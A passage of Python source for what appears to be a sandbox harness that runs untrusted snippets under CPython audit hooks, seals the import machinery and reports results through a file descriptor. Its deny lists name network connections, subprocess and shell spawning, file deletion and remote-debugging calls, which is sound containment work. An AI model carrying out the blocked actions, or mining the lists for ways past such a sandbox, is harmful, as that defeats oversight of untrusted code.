            _os.path.realpath(_os.path.join(base, "psycopg", "pq", "__init__.py"))
            for base in _sys.path
            if base and _os.path.isfile(_os.path.join(base, "psycopg", "pq", "__init__.py"))
        )
        PROTECTED_IMPORTER_REALS = (
            ALLOWED_SUBPROCESS_IMPORTERS
            | {
                STDLIB_SUBPROCESS_REAL,
                STDLIB_IMPORTLIB_INIT_REAL,
                STDLIB_IMPORTLIB_UTIL_REAL,
                STDLIB_CONCURRENT_FUTURES_INIT_REAL,
                STDLIB_TYPES_REAL,
                STDLIB_ASYNCIO_TASKS_REAL,
                STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL,
                STDLIB_ASYNCIO_RUNNERS_REAL,
                STDLIB_SOCKET_REAL,
                STDLIB_SIGNAL_REAL,
            }
            | PSYCOPG_PQ_MISC_REALS
            | PSYCOPG_PQ_INIT_REALS
        )
        PROTECTED_FILENAME_SUFFIXES = (
            _os.sep + _os.path.join("psycopg", "pq", "misc.py"),
            _os.sep + _os.path.join("psycopg", "pq", "__init__.py"),
            _os.sep + "subprocess.py",
            _os.sep + _os.path.join("importlib", "__init__.py"),
            _os.sep + _os.path.join("importlib", "util.py"),
            _os.sep + _os.path.join("concurrent", "futures", "__init__.py"),
            _os.sep + _os.path.join("asyncio", "base_events.py"),
            _os.sep + _os.path.join("asyncio", "subprocess.py"),
            _os.sep + _os.path.join("asyncio", "unix_events.py"),
            _os.sep + _os.path.join("asyncio", "tasks.py"),
            _os.sep + _os.path.join("asyncio", "selector_events.py"),
            _os.sep + _os.path.join("asyncio", "runners.py"),
            _os.sep + "types.py",
            _os.sep + "socket.py",
            _os.sep + "signal.py",
        )

        BLOCKED = frozenset({
            "socket.connect", "socket.sendto", "socket.sendmsg", "socket.sendmsg_afalg",
            "socket.bind", "socket.getaddrinfo", "socket.gethostbyname", "socket.gethostbyname_ex",
            "socket.gethostbyaddr", "socket.getnameinfo", "socket.sethostname",
            "socket.socketpair",
            "http.client.connect", "urllib.Request", "sqlite3.connect",
            "psycopg.libpq.connect",
            "subprocess.Popen", "os.system", "os.posix_spawn", "os.exec",
            "os.fork", "os.forkpty", "os.openpty", "os._exit",
            "os.mkdir", "os.rmdir", "os.chmod", "os.chown", "os.symlink", "os.link",
            "os.mkfifo", "os.mknod", "os.replace", "os.rename", "os.remove", "os.unlink",
            "os.truncate", "os.utime", "os.chflags", "os.lchflags",
            "os.kill", "os.killpg", "os.putenv", "os.unsetenv",
            "os.umask", "os.chdir", "os.fchdir",
            "os.dup.report_fd", "os.dup2.report_fd", "os.close.report_fd", "os.closerange.report_fd",
            "resource.setrlimit",
            "signal.alarm", "signal.setitimer", "signal.raise_signal", "signal.pthread_kill", "signal.signal",
            "shutil.copyfile", "shutil.move", "shutil.rmtree", "shutil.chown",
            "webbrowser.open",
            "sys.remote_exec", "cpython.remote_debugger_script",
            "sys.settrace", "sys.setprofile",
            "threading.settrace", "threading.setprofile",
            "threading.settrace_all_threads", "threading.setprofile_all_threads",
            "gc.get_objects", "gc.get_referents", "gc.get_referrers",
            "sys._current_frames", "sys._current_exceptions",
            "syslog.openlog", "syslog.syslog", "syslog.setlogmask",
        })
        BLOCKED_PREFIXES = (
            "os.posix_spawn", "os.exec", "os.spawn", "subprocess.",
            "ctypes.", "psycopg.libpq.", "webbrowser.",
            "_interpreters.", "_xxsubinterpreters.", "sys.remote_exec",
            "sys.monitoring.", "fcntl.",
            "syslog.", "seal_finder.", "_imp.",
        )
        NATIVE_SEALED_MODS = frozenset({
            "_ctypes", "_posixsubprocess",
            "psycopg_binary", "psycopg_binary.pq", "psycopg_binary._psycopg",
            "psycopg_c", "psycopg_c.pq", "psycopg_c._psycopg",
            "psycopg.pq.pq_ctypes",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_cffi_backend", "_dbm", "_gdbm", "syslog", "_posixshmem",
        })
        NATIVE_SEALED_PATH_TOKENS = (
            "_ctypes", "_posixsubprocess", "psycopg_binary", "psycopg_c", "libpq",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_cffi_backend", "_dbm", "_gdbm", "syslog", "_posixshmem",
        )
        BLOCKED_IMPORT_EXACT = frozenset({
            "posix", "_imp", "_frozen_importlib", "_frozen_importlib_external",
            "http.server", "logging.handlers", "logging.config",
            "concurrent.interpreters", "concurrent.futures.interpreter",
            "_xxinterpchannels", "_xxinterpqueues",
        })
        BLOCKED_IMPORT_ROOTS = frozenset({
            "httpcore", "pty", "webbrowser", "xmlrpc", "smtplib", "ftplib", "poplib", "imaplib",
            "runpy", "code", "zipimport", "pydoc", "cProfile", "timeit", "socketserver",
            "multiprocessing", "cffi", "_cffi_backend", "_posixshmem",
            "psycopg_pool", "psycopg2", "asyncpg", "pymysql",
            "pymongo", "redis", "sqlalchemy", "requests", "aiohttp", "urllib3",
            "openai", "anthropic", "google", "boto3", "torch", "tensorflow", "jax",
            "transformers", "datasets", "peft", "trl", "wandb", "mlflow", "posthog",
            "sentry_sdk", "opentelemetry", "langfuse", "litellm", "cohere",
            "ensurepip", "pip", "venv",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues", "interpreters",
            "dbm", "_dbm", "_gdbm", "shelve", "syslog",
        })
        STRICT_IMPORT_EXTRA = frozenset({"_socket", "_ssl", "_sqlite3", "anyio"})
        STRICT_IMPORTS = _os.environ.get("AUDIT_STRICT_IMPORTS") == "1"

        # Pop harness env vars BEFORE sys.addaudithook() (since os.unsetenv is blocked by the hook).
        _report_fd = int(_os.environ.pop("AUDIT_REPORT_FD"))
        _snippet_src = _os.environ.pop("AUDIT_SNIPPET")
        _audit_nonce = _os.environ.pop("AUDIT_NONCE")

        # Pre-import all harmless C builtins before permanently erasing _imp.create_builtin.
        _SKIP_PREIMPORT_BUILTINS = (
            PREHOOK_SENSITIVE
            | BLOCKED_IMPORT_EXACT
            | BLOCKED_IMPORT_ROOTS
            | NATIVE_SEALED_MODS
            | STRICT_IMPORT_EXTRA
            | frozenset({"__main__", "_imp", "posix"})
        )
        for _bname in _sys.builtin_module_names:
            if _bname not in _SKIP_PREIMPORT_BUILTINS and _bname not in _sys.modules:
                __import__(_bname)
        import atexit as _atexit, operator as _operator, signal as _signal_mod, threading as _threading
        post_builtin_overlap = sorted(PREHOOK_SENSITIVE & set(_sys.modules))
        if post_builtin_overlap:
            raise RuntimeError(f"sensitive modules loaded during builtin pre-import: {post_builtin_overlap}")

        _raw_os_write = _os.write
        _raw_os_exit = _os._exit
        _raw_os_fstat = _os.fstat
        _raw_os_stat = _os.stat
        _raw_os_lstat = _os.lstat
        _raw_os_readlink = _os.readlink
        _raw_os_getcwd = _os.getcwd
        _raw_getframe = _sys._getframe
        _raw_audit = _sys.audit
        _operator_index = _operator.index
        _atexit_run = _atexit._run_exitfuncs
        _threading_enumerate = _threading.enumerate
        _threading_main = _threading.main_thread
        _Thread_join = _threading.Thread.join
        _Thread_daemon = _threading.Thread.daemon.fget

        _st0 = _raw_os_fstat(_report_fd)
        _report_ino = (_st0.st_dev, _st0.st_ino)

        def _safe_realpath(
            p,
            *,
            _type=type,
            _str=str,
            _list=list,
            _os_lstat=_raw_os_lstat,
            _os_readlink=_raw_os_readlink,
            _os_getcwd=_raw_os_getcwd,
            _OSError=OSError,
            _S_IFMT=0o170000,
            _S_IFLNK=0o120000,
        ):
            if _type(p) is not _str or not p:
                return ""
            if not p.startswith("/"):
                p = _os_getcwd() + "/" + p
            parts = _list(p.split("/"))
            parts.reverse()
            resolved = []
            hops = 0
            while parts:
                comp = parts.pop()
                if not comp or comp == ".":
                    continue
                if comp == "..":
                    if resolved:
                        resolved.pop()
                    continue
                candidate = "/" + "/".join(resolved + [comp])
                try:
                    st = _os_lstat(candidate)
                except _OSError:
                    resolved.append(comp)
                    continue
                if (st.st_mode & _S_IFMT) == _S_IFLNK:
                    hops += 1
                    if hops > 64:
                        resolved.append(comp)
                        continue
                    try:
                        link = _os_readlink(candidate)
                    except _OSError:
                        resolved.append(comp)
                        continue
                    if link.startswith("/"):
                        resolved = []
                    link_parts = link.split("/")
                    link_parts.reverse()
                    parts.extend(link_parts)
                    continue
                resolved.append(comp)
            return "/" + "/".join(resolved)

        if _safe_realpath.__closure__ is not None or _safe_realpath.__code__.co_freevars or _safe_realpath.__code__.co_cellvars:
            raise RuntimeError("_safe_realpath must have zero closure or cell variables")

        def _collect_mod_codes(_mod, _allowed_mods):
            _codes = []
            _seen = set()

            def _walk_code(_c):
                _cid = id(_c)
                if _cid in _seen:
                    return
                _seen.add(_cid)
                _codes.append(_c)
                for _const in _c.co_consts:
                    if isinstance(_const, _types.CodeType):
                        _walk_code(_const)

            def _walk_obj(_o):
                _oid = id(_o)
                if _oid in _seen:
                    return
                _seen.add(_oid)
                if isinstance(_o, _types.CodeType):
                    _walk_code(_o)
                elif isinstance(_o, _types.FunctionType):
                    _walk_code(_o.__code__)
                elif isinstance(_o, (classmethod, staticmethod)):
                    _walk_obj(_o.__func__)
                elif isinstance(_o, property):
                    for _fn in (_o.fget, _o.fset, _o.fdel):
                        if _fn is not None:
                            _walk_obj(_fn)
                elif isinstance(_o, type) and getattr(_o, "__module__", None) in _allowed_mods:
                    for _v in _o.__dict__.values():
                        _walk_obj(_v)

            for _v in _mod.__dict__.values():
                _walk_obj(_v)
            return tuple(_codes)

        _fi_mod = _sys.modules["_frozen_importlib"]
        _fie_mod = _sys.modules["_frozen_importlib_external"]
        _fi_codes = _collect_mod_codes(_fi_mod, ("_frozen_importlib",))
        _fie_codes = _collect_mod_codes(_fie_mod, ("_frozen_importlib_external",))
        _CALL_WITH_FRAMES_REMOVED_ID = id(_fi_mod._call_with_frames_removed.__code__)
        _FIND_AND_LOAD_CODE_ID = id(_fi_mod._find_and_load.__code__)
        _COMPILE_BYTECODE_CODE_ID = id(_fie_mod._compile_bytecode.__code__)
        _FROZEN_IMPORTLIB_CODE_IDS = frozenset(id(c) for c in (_fi_codes + _fie_codes))
        _FROZEN_IMPORTLIB_EXT_CODE_IDS = frozenset(id(c) for c in _fie_codes)

        _SOURCE_FILE_LOADER_CLS = _fie_mod.SourceFileLoader
        _SOURCELESS_FILE_LOADER_CLS = _fie_mod.SourcelessFileLoader
        _EXTENSION_FILE_LOADER_CLS = _fie_mod.ExtensionFileLoader
        _FILE_FINDER_CLS = _fie_mod.FileFinder
        _FROZEN_IMPORTER_CLS = _fi_mod.FrozenImporter
        _ALLOWED_FF_LOADERS = (
            _EXTENSION_FILE_LOADER_CLS,
            _SOURCE_FILE_LOADER_CLS,
            _SOURCELESS_FILE_LOADER_CLS,
        )
        _ALLOWED_FF_KEYS = frozenset({
            "path", "_loaders", "_path_mtime", "_path_cache", "_relaxed_path_cache",
        })
        _PINNED_LOADER_CLASSES = (
            _fie_mod.SourceFileLoader,
            _fie_mod.SourcelessFileLoader,
            _fie_mod.ExtensionFileLoader,
            _fie_mod.SourceLoader,
            _fie_mod.FileLoader,
            _fie_mod._LoaderBasics,
            _fie_mod.FileFinder,
            _fie_mod.PathFinder,
            _fi_mod.FrozenImporter,
            _fi_mod.BuiltinImporter,
        )
        _PINNED_LOADER_SPECS = tuple(
            (cls, cls.__bases__, tuple(sorted((k, id(v)) for k, v in cls.__dict__.items())))
            for cls in _PINNED_LOADER_CLASSES
        )
        _pinned_loader_vals = tuple(v for cls in _PINNED_LOADER_CLASSES for v in cls.__dict__.values())
        _LOADER_METHOD_CODE_IDS = frozenset(
            id(c)
            for cls in (
                _fie_mod.SourceFileLoader,
                _fie_mod.SourcelessFileLoader,
                _fie_mod.SourceLoader,
                _fie_mod.FileLoader,
                _fie_mod._LoaderBasics,
            )
            for c in _collect_mod_codes(cls, ("_frozen_importlib_external",))
        )
        _FROZEN_IMPORTER_CODE_IDS = frozenset(
            id(c) for c in _collect_mod_codes(_fi_mod.FrozenImporter, ("_frozen_importlib",))
        )
        _ORIG_FIE_IO_ID = id(_fie_mod._io)
        _ORIG_FILEIO_ID = id(_fie_mod._io.FileIO)

        _import_roots = []
        for _r in (
            STDLIB_REAL,
            REPO_REAL,
            _sys.prefix,
            _sys.base_prefix,
            _sys.exec_prefix,
            _sys.base_exec_prefix,
            *_sys.path,
        ):
            if _r and _os.path.isdir(_r):
                _rp = _os.path.realpath(_r)
                if _rp and _rp != "/":
                    if not _rp.endswith("/"):
                        _rp = _rp + "/"
                    if _rp not in _import_roots:
                        _import_roots.append(_rp)
        _ALLOWED_IMPORT_ROOT_PREFIXES = tuple(_import_roots)

        _OK_TAG = object()

        def _make_socketpair_stub(_audit=_raw_audit, _pe=PermissionError):
            def _socketpair_stub(*a, **kw):
                _out = []
                _audit("_harness.socketpair.call", a, kw, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:socket.socketpair")
                _, _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _socketpair_stub

        _socketpair_stub = _make_socketpair_stub()

        def _make_signal_stub(_audit=_raw_audit, _pe=PermissionError):
            def _signal_stub(signalnum, handler):
                _out = []
                _audit("_harness.signal.call", signalnum, handler, _out)
                if not _out:
                    raise _pe("audit-hook-blocked:signal.signal")
                _, _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _signal_stub

        _signal_stub = _make_signal_stub()

        def _make_fix_co_filename_stub(_audit=_raw_audit, _pe=PermissionError):
            def _fix_co_filename_stub(code, path):
                _out = []
                _audit("_harness.imp.fix_co_filename", code, path, _out)
                if not _out:
                    raise _pe(f"audit-hook-blocked:_imp._fix_co_filename:{path}")
                _, _ok, _val = _out[0]
                if not _ok:
                    raise _val
                return _val
            return _fix_co_filename_stub

        _fix_co_filename_stub = _make_fix_co_filename_stub()

        _imp_mod = _sys.modules.get("_imp")
        _orig_fix_co_filename = None
        _sealed_imp = None
        if _imp_mod is not None:
            _sealed_imp = _types.ModuleType("_imp")
            for _safe_imp_attr in (
                "source_hash",
                "extension_suffixes",
                "is_builtin",
                "is_frozen",
                "is_frozen_package",
                "check_hash_based_pycs",
                "lock_held",
                "pyc_magic_number_token",
                "_override_multi_interp_extensions_check",
            ):
                if hasattr(_imp_mod, _safe_imp_attr):
                    setattr(_sealed_imp, _safe_imp_attr, getattr(_imp_mod, _safe_imp_attr))

            def _blocked_create_builtin(spec, *, _audit=_raw_audit, _pe=PermissionError):
                name = getattr(spec, "name", "")
                _audit("_imp.create_builtin", name)
                raise _pe(f"audit-hook-blocked:_imp.create_builtin:{name}")

            def _blocked_exec_builtin(mod, *, _audit=_raw_audit, _pe=PermissionError):
                name = getattr(mod, "__name__", "")
                _audit("_imp.exec_builtin", name)
                raise _pe(f"audit-hook-blocked:_imp.exec_builtin:{name}")

            def _blocked_init_frozen(name, *, _audit=_raw_audit, _pe=PermissionError):
                _audit("_imp.init_frozen", name)
                raise _pe(f"audit-hook-blocked:_imp.init_frozen:{name}")

            _imp_mod.create_builtin = _blocked_create_builtin
            if hasattr(_imp_mod, "exec_builtin"):
                _imp_mod.exec_builtin = _blocked_exec_builtin
            if hasattr(_imp_mod, "init_frozen"):
                _imp_mod.init_frozen = _blocked_init_frozen
            if hasattr(_imp_mod, "_fix_co_filename"):
                _orig_fix_co_filename = _imp_mod._fix_co_filename
                _imp_mod._fix_co_filename = _fix_co_filename_stub
            _sys.modules.pop("_imp", None)

        _SEAL_FINDER, _SEAL_FINDER_CLS, _finder_codes, _exec_codes, _run_pop_exec_code = _build_seal_finder(
            _ModuleSpec,
            _types,
            _sys,
            _sealed_imp,
            _raw_audit,
            _socketpair_stub,
        )
        _RUN_POP_EXEC_CODE_ID = id(_run_pop_exec_code)
        _ORIG_SEAL_CLS_ID = id(_SEAL_FINDER_CLS)
        _ORIG_SEAL_BASES = _SEAL_FINDER_CLS.__bases__
        _ORIG_SEAL_CLS_DICT = tuple(sorted((k, id(v)) for k, v in _SEAL_FINDER_CLS.__dict__.items()))
        _seal_cls_vals = tuple(_SEAL_FINDER_CLS.__dict__.values())

        _snippet_main = _types.ModuleType("__main__")
        _snippet_code = compile(_snippet_src, "<audit-snippet>", "exec")
        _nonce_bytes = _audit_nonce.encode("ascii")

        _keepalive_refs = (
            _SEAL_FINDER,
            _SEAL_FINDER_CLS,
            _seal_cls_vals,
            _PINNED_LOADER_CLASSES,
            _pinned_loader_vals,
            _sys.meta_path,
            _finder_codes,
            _exec_codes,
            _fi_codes,
            _fie_codes,
            _safe_realpath.__code__,
            _socketpair_stub.__code__,
            _signal_stub.__code__,
            _fix_co_filename_stub.__code__,
            _install_harness.__code__,
            _build_seal_finder.__code__,
        )

        class _HarnessContext:
            __slots__ = ()

            def __enter__(self, *, _code=_snippet_code, _ns=_snippet_main.__dict__):
                return _code, _ns

            def __exit__(
                self,
                exc_type,
                exc_val,
                _tb,
                *,
                _report_fd=_report_fd,
                _report_ino=_report_ino,
                _nonce_bytes=_nonce_bytes,
                _os_fstat=_raw_os_fstat,
                _os_write=_raw_os_write,
                _os_exit=_raw_os_exit,
                _atexit_run=_atexit_run,
                _t_enum=_threading_enumerate,
                _t_main=_threading_main,
                _Thread_join=_Thread_join,
                _Thread_daemon=_Thread_daemon,
                _getattr=getattr,
                _str=str,
                _len=len,
                _BaseException=BaseException,
                _keepalive=_keepalive_refs,
            ):
                # Flush atexit callbacks and join non-daemon threads BEFORE writing END marker.
                # Keep _report_fd open afterwards so any late atexit/thread violation during
                # Py_FinalizeEx still streams V:<hex> to the parent before kernel EOF.
                try:
                    _atexit_run()
                except _BaseException:
                    pass
                try:
                    _main_t = _t_main()
                    for _t in _t_enum():
                        if _t is not _main_t and not _Thread_daemon(_t):
                            _Thread_join(_t, timeout=5.0)
                except _BaseException:
                    pass
                if exc_type is None:
                    _err_hex = b""
                else:
                    _ename = _getattr(exc_type, "__name__", "Exception")
                    try:
                        _emsg = f"{_ename}: {_str(exc_val)}"
                    except _BaseException:
                        _emsg = _ename
                    _err_hex = _emsg.encode("utf-8", "replace")[:2048].hex().encode("ascii")
                _end_line = b"E:" + _nonce_bytes + b":" + _err_hex + b"\\n"
                try:
                    _st = _os_fstat(_report_fd)
                    if (_st.st_dev, _st.st_ino) != _report_ino:
                        _os_exit(99)
                    _off = 0
                    while _off < _len(_end_line):
                        _n = _os_write(_report_fd, _end_line[_off:])
                        if _n <= 0:
                            _os_exit(99)
                        _off += _n
                except _BaseException:
                    _os_exit(99)
                return True

        _HARNESS_CODE_IDS = frozenset(
            id(c)
            for c in (
                _install_harness.__code__,
                _build_seal_finder.__code__,
                _safe_realpath.__code__,
                _socketpair_stub.__code__,
                _signal_stub.__code__,
                _fix_co_filename_stub.__code__,
                *_finder_codes,
                _HarnessContext.__enter__.__code__,
                _HarnessContext.__exit__.__code__,
            )
        )
        _POP_EXEC_CODE_IDS = tuple((id(c), name) for c, name in _exec_codes)
        _sys.meta_path.insert(0, _SEAL_FINDER)
        _ORIG_META_PATH_ID = id(_sys.meta_path)
        _ORIG_META_PATH_IDS = tuple(id(_x) for _x in _sys.meta_path)
        _ORIG_PATH_HOOKS_ID = id(_sys.path_hooks)
        _ORIG_PATH_HOOKS_IDS = tuple(id(_x) for _x in _sys.path_hooks)
        _ORIG_PATH_IMPORTER_CACHE_ID = id(_sys.path_importer_cache)
        _SEAL_FINDER_ID = id(_SEAL_FINDER)
        _meta_path_keepalive = tuple(_sys.meta_path)
        _path_hooks_keepalive = tuple(_sys.path_hooks)

        def _verify_import_machinery(
            *,
            _sys=_sys,
            _id=id,
            _type=type,
            _list=list,
            _dict=dict,
            _tuple=tuple,
            _str=str,
            _len=len,
            _range=range,
            _dict_values=dict.values,
            _dict_get=dict.get,
            _type_getattribute=type.__getattribute__,
            _object_getattribute=object.__getattribute__,
            _ORIG_META_PATH_ID=_ORIG_META_PATH_ID,
            _ORIG_META_PATH_IDS=_ORIG_META_PATH_IDS,
            _ORIG_PATH_HOOKS_ID=_ORIG_PATH_HOOKS_ID,
            _ORIG_PATH_HOOKS_IDS=_ORIG_PATH_HOOKS_IDS,
            _ORIG_PATH_IMPORTER_CACHE_ID=_ORIG_PATH_IMPORTER_CACHE_ID,
            _SEAL_FINDER_ID=_SEAL_FINDER_ID,
            _ORIG_SEAL_CLS_ID=_ORIG_SEAL_CLS_ID,
            _ORIG_SEAL_BASES=_ORIG_SEAL_BASES,
            _ORIG_SEAL_CLS_DICT=_ORIG_SEAL_CLS_DICT,
            _FILE_FINDER_CLS=_FILE_FINDER_CLS,
            _ALLOWED_FF_LOADERS=_ALLOWED_FF_LOADERS,
            _ALLOWED_FF_KEYS=_ALLOWED_FF_KEYS,
        ):
            _mp = _sys.meta_path
            if _type(_mp) is not _list or _id(_mp) != _ORIG_META_PATH_ID or _len(_mp) != _len(_ORIG_META_PATH_IDS):
                return False
            for _i in _range(_len(_ORIG_META_PATH_IDS)):
                if _id(_mp[_i]) != _ORIG_META_PATH_IDS[_i]:
                    return False
            if _id(_mp[0]) != _SEAL_FINDER_ID:
                return False
            _seal_cls = _type(_mp[0])
            if _id(_seal_cls) != _ORIG_SEAL_CLS_ID or _type_getattribute(_seal_cls, "__bases__") != _ORIG_SEAL_BASES:
                return False
            _cls_dict = _type_getattribute(_seal_cls, "__dict__")
            if _len(_cls_dict) != _len(_ORIG_SEAL_CLS_DICT):
                return False
            for _ck, _cid in _ORIG_SEAL_CLS_DICT:
                if _ck not in _cls_dict or _id(_cls_dict[_ck]) != _cid:
                    return False
            _ph = _sys.path_hooks
            if _type(_ph) is not _list or _id(_ph) != _ORIG_PATH_HOOKS_ID or _len(_ph) != _len(_ORIG_PATH_HOOKS_IDS):
                return False
            for _i in _range(_len(_ORIG_PATH_HOOKS_IDS)):
                if _id(_ph[_i]) != _ORIG_PATH_HOOKS_IDS[_i]:
                    return False
            _pic = _sys.path_importer_cache
            if _type(_pic) is not _dict or _id(_pic) != _ORIG_PATH_IMPORTER_CACHE_ID:
                return False
            for _v in _dict_values(_pic):
                if _v is None:
                    continue
                if _type(_v) is not _FILE_FINDER_CLS:
                    return False
                _vd = _object_getattribute(_v, "__dict__")
                if _type(_vd) is not _dict:
                    return False
                for _vk in _vd:
                    if _vk not in _ALLOWED_FF_KEYS:
                        return False
                _loaders = _dict_get(_vd, "_loaders")
                if _type(_loaders) is not _list:
                    return False
                for _pair in _loaders:
                    if _type(_pair) is not _tuple or _len(_pair) != 2 or _type(_pair[0]) is not _str:
                        return False
                    _lcls = _pair[1]
                    _ok_l = False
                    for _al in _ALLOWED_FF_LOADERS:
                        if _lcls is _al:
                            _ok_l = True
                            break
                    if not _ok_l:
                        return False
            return True

        if (
            _verify_import_machinery.__closure__ is not None
            or _verify_import_machinery.__code__.co_freevars
            or _verify_import_machinery.__code__.co_cellvars
        ):
            raise RuntimeError("_verify_import_machinery must have zero closure or cell variables")

        def _verify_importlib_loader_stack(
            imm,
            _expected_path=None,
            *,
            _id=id,
            _type=type,
            _str=str,
            _dict=dict,
            _len=len,
            _OSError=OSError,
            _S_IFMT=0o170000,
            _S_IFREG=0o100000,
            _os_stat=_raw_os_stat,
            _realpath=_safe_realpath,
            _dict_get=dict.get,
            _type_getattribute=type.__getattribute__,
            _object_getattribute=object.__getattribute__,
            _verify_machinery=_verify_import_machinery,
            _CALL_WITH_FRAMES_REMOVED_ID=_CALL_WITH_FRAMES_REMOVED_ID,
            _FIND_AND_LOAD_CODE_ID=_FIND_AND_LOAD_CODE_ID,
            _FROZEN_IMPORTLIB_CODE_IDS=_FROZEN_IMPORTLIB_CODE_IDS,
            _HARNESS_CODE_IDS=_HARNESS_CODE_IDS,
            _LOADER_METHOD_CODE_IDS=_LOADER_METHOD_CODE_IDS,
            _FROZEN_IMPORTER_CODE_IDS=_FROZEN_IMPORTER_CODE_IDS,
            _SOURCE_FILE_LOADER_CLS=_SOURCE_FILE_LOADER_CLS,
            _FROZEN_IMPORTER_CLS=_FROZEN_IMPORTER_CLS,
            _PINNED_LOADER_SPECS=_PINNED_LOADER_SPECS,
            _FIE_MOD=_fie_mod,
            _ORIG_FIE_IO_ID=_ORIG_FIE_IO_ID,
            _ORIG_FILEIO_ID=_ORIG_FILEIO_ID,
            _ALLOWED_IMPORT_ROOT_PREFIXES=_ALLOWED_IMPORT_ROOT_PREFIXES,
        ):
            if not _verify_machinery():
                return False
            while imm is not None and _id(imm.f_code) == _CALL_WITH_FRAMES_REMOVED_ID:
                imm = imm.f_back
            if imm is None or _id(imm.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS:
                return False
            imm_back = imm.f_back
            if imm_back is None or (
                _id(imm_back.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS
                and _id(imm_back.f_code) not in _HARNESS_CODE_IDS
            ):
                return False
            # Verify importlib loader classes and _frozen_importlib_external._io are unmutated.
            _fie_io = _FIE_MOD._io
            if _id(_fie_io) != _ORIG_FIE_IO_ID or _id(_fie_io.FileIO) != _ORIG_FILEIO_ID:
                return False
            for _lcls, _lbases, _litems in _PINNED_LOADER_SPECS:
                if _type_getattribute(_lcls, "__bases__") != _lbases:
                    return False
                _ld = _type_getattribute(_lcls, "__dict__")
                if _len(_ld) != _len(_litems):
                    return False
                for _lk, _lcid in _litems:
                    if _lk not in _ld or _id(_ld[_lk]) != _lcid:
                        return False
            if _expected_path is not None:
                if _type(_expected_path) is not _str or not _expected_path:
                    return False
                _exp_real = _realpath(_expected_path)
            else:
                _exp_real = None
            # Walk up the active call stack: require real _find_and_load AND genuine, unsubclassed,
            # instance-clean SourceFileLoader (NO SourcelessFileLoader!) backed by a regular on-disk
            # file inside pinned import roots (rejecting /dev/fd/<pipe> FIFOs).
            _has_find_and_load = False
            _saw_loader_match = False
            _f = imm
            while _f is not None:
                _fcid = _id(_f.f_code)
                if _fcid in _LOADER_METHOD_CODE_IDS:
                    _ldr = _f.f_locals.get("self")
                    if _ldr is None:
                        return False
                    if _type(_ldr) is not _SOURCE_FILE_LOADER_CLS:
                        return False
                    _ldr_dict = _object_getattribute(_ldr, "__dict__")
                    if _type(_ldr_dict) is not _dict:
                        return False
                    for _dk in _ldr_dict:
                        if _dk != "name" and _dk != "path":
                            return False
                    _ldr_path = _dict_get(_ldr_dict, "path")
                    if _type(_ldr_path) is not _str or not _ldr_path:
                        return False
                    try:
                        _st = _os_stat(_ldr_path)
                    except _OSError:
                        return False
                    if (_st.st_mode & _S_IFMT) != _S_IFREG:
                        return False
                    _ldr_real = _realpath(_ldr_path)
                    if not _ldr_real.startswith(_ALLOWED_IMPORT_ROOT_PREFIXES):
                        return False
                    if not _saw_loader_match:
                        if _exp_real is not None and _ldr_real != _exp_real:
                            return False
                        _saw_loader_match = True
                elif _fcid in _FROZEN_IMPORTER_CODE_IDS:
                    _fcls = _f.f_locals.get("cls")
                    if _fcls is not None and _fcls is not _FROZEN_IMPORTER_CLS:
                        return False
                if _fcid == _FIND_AND_LOAD_CODE_ID:
                    _has_find_and_load = True
                    break
                _f = _f.f_back
            if not _has_find_and_load:
                return False
            if _exp_real is not None and not _saw_loader_match:
                return False
            return True

        if (
            _verify_importlib_loader_stack.__closure__ is not None
            or _verify_importlib_loader_stack.__code__.co_freevars
            or _verify_importlib_loader_stack.__code__.co_cellvars
        ):
            raise RuntimeError("_verify_importlib_loader_stack must have zero closure or cell variables")

        class _OnceSlot:
            __slots__ = ("_fn",)

            def __init__(self):
                self._fn = None

        _sp_slot = _OnceSlot()
        _Signals_cls = _signal_mod.Signals
        _SIGINT_VAL = int(_signal_mod.SIGINT)
        _signal_c_mod = _sys.modules.get("_signal")
        _orig_signal = getattr(_signal_c_mod, "signal", None) if _signal_c_mod is not None else None

        # Hook #1: private non-raising dispatcher holding raw C callables exclusively in CPython's
        # C audit-hook list (never raises, never invokes user dunder protocols on untrusted args).
        def _dispatch_hook(
            event,
            args,
            *,
            _id=id,
            _type=type,
            _str=str,
            _int=int,
            _int_eq=int.__eq__,
            _Signals_cls=_Signals_cls,
            _CodeType=_types.CodeType,
            _list=list,
            _tuple=tuple,
            _dict=dict,
            _dict_get=dict.get,
            _len=len,
            _BaseException=BaseException,
            _StopIter=StopIteration,
            _realpath=_safe_realpath,
            _verify_loader=_verify_importlib_loader_stack,
            _OK_TAG=_OK_TAG,
            _RUN_POP_EXEC_CODE_ID=_RUN_POP_EXEC_CODE_ID,
            _COMPILE_BYTECODE_CODE_ID=_COMPILE_BYTECODE_CODE_ID,
            _FIX_CO_STUB_ID=id(_fix_co_filename_stub.__code__),
            _SIGNAL_STUB_ID=id(_signal_stub.__code__),
            _SOCKETPAIR_STUB_ID=id(_socketpair_stub.__code__),
            _SIGINT_VAL=_SIGINT_VAL,
            _STDLIB_SIGNAL_REAL=STDLIB_SIGNAL_REAL,
            _STDLIB_ASYNCIO_RUNNERS_REAL=STDLIB_ASYNCIO_RUNNERS_REAL,
            _STDLIB_SOCKET_REAL=STDLIB_SOCKET_REAL,
            _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL=STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL,
            _orig_fix_co_filename=_orig_fix_co_filename,
            _orig_signal=_orig_signal,
            _sp_slot=_sp_slot,
        ):
            try:
                if event == "_harness.socketpair.register":
                    if _len(args) == 1 and _sp_slot._fn is None:
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            _f = _e.__traceback__.tb_frame.f_back
                        if _f is not None and _id(_f.f_code) == _RUN_POP_EXEC_CODE_ID:
                            _sp_slot._fn = args[0]
                    return
                if event == "_harness.imp.fix_co_filename":
                    if _orig_fix_co_filename is None or _len(args) != 3:
                        return
                    _code, _path, _out = args
                    if (
                        _type(_code) is not _CodeType
                        or _type(_path) is not _str
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
